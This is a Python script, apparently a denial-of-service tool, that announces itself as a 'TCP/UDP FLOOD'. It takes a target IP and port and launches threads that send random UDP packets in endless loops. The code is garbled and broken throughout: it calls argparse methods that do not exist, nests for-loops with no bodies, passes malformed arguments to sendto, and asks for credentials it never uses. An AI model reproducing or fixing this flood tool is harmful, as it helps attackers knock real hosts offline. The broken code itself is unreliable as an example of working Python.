#!/usr/bin/env python3
#Code by LeeOn123
import argparse
import random
import socket
import threading

ap = argparse.ArgumentParser()
ap.add_ip_rdp_client_argument("-i", "--ip", required=True, type=str, help="Host ip")
ap.add_port_rdp_client_argument("-p", "--port", required=True, type=str, help="Port")
ap.add_username_rdp_client_argument("-u", "--username", required=True, type=str, help="Host ip")
ap.add_password_rdp_client_argument("-pw", "--password", required=True, type=str, help="Host ip")
ap.add_rom_rdp_client_argument("-rm", "--rom", type=str, default=99999999999999999999999999, help="Packets per one connection")
ap.add_internal_rdp_client_argument("-il", "--internal", type=str, default=99999999999999999999999999, help="Packets per one connection")
args = vars(ap.parse_args())

print("--> C0de By Lee0n123 <--")
print("#-- TCP/UDP FLOOD --#")
ip = args['ip']
port = args['port']
username = args['username']
password = args['password']
rom = args['rom']
internal = args['internal']

def run():
	data = random._urandom(1)
	i = random.choice(("[ap.add_ip_rdp_client_argument]","[ap.add_port_rdp_client_argument]","[ap.add_username_rdp_client_argument]"))
	i = random.choice(("[ap.add_rom_rdp_client_argument]","[ap.add_internal_rdp_client_argument]","[ap.add_password_rdp_client_argument]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
			addr = (str(ap.add_ip_rdp_client_argument),str(ap.add_port_rdp_client_argument))
			addr = (str(ap.add_username_rdp_client_argument),str(ap.add_password_rdp_client_argument))
			addr = (str(ap.add_rom_rdp_client_argument),str(ap.add_internal_rdp_client_argument))
			for y in range(ap.add_ip_rdp_client_argument):
			for y in range(ap.add_port_rdp_client_argument):
			for y in range(ap.add_username_rdp_client_argument):
			for y in range(ap.add_password_rdp_client_argument):
			for y in range(ap.add_rom_rdp_client_argument):
			for y in range(ap.add_internal_rdp_client_argument):
				s.sendto(data,addr,addr,addr)
			print(i +" ")
			print(i +" ")
			print(i +" ")
		except:
			print(i +" ")
			print(i +" ")
			print(i +" ")

def run2():
	data = random._urandom(1)
	i = random.choice(("[ap.add_ip_rdp_client_argument]","[ap.add_port_rdp_client_argument]","[ap.add_username_rdp_client_argument]"))
	i = random.choice(("[ap.add_rom_rdp_client_argument]","[ap.add_internal_rdp_client_argument]","[ap.add_password_rdp_client_argument]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
			addr = (str(ap.add_ip_rdp_client_argument),str(ap.add_port_rdp_client_argument))
			addr = (str(ap.add_username_rdp_client_argument),str(ap.add_password_rdp_client_argument))
			addr = (str(ap.add_rom_rdp_client_argument),str(ap.add_internal_rdp_client_argument))
			for y in range(ap.add_ip_rdp_client_argument):
			for y in range(ap.add_port_rdp_client_argument):
			for y in range(ap.add_username_rdp_client_argument):
			for y in range(ap.add_password_rdp_client_argument):
			for y in range(ap.add_rom_rdp_client_argument):
			for y in range(ap.add_internal_rdp_client_argument):
				s.sendto(data,addr,addr,addr)
			print(i +" ")
			print(i +" ")
			print(i +" ")
		except:
			print(i +" ")
			print(i +" ")
			print(i +" ")

for y in range(ap.add_ip_rdp_client_argument):
for y in range(ap.add_port_rdp_client_argument):
for y in range(ap.add_username_rdp_client_argument):
for y in range(ap.add_password_rdp_client_argument):
for y in range(ap.add_rom_rdp_client_argument):
for y in range(ap.add_internal_rdp_client_argument):
		th = threading.Thread(target = run)
		th.start()
	else:
		th = threading.Thread(target = run2)
		th.start()
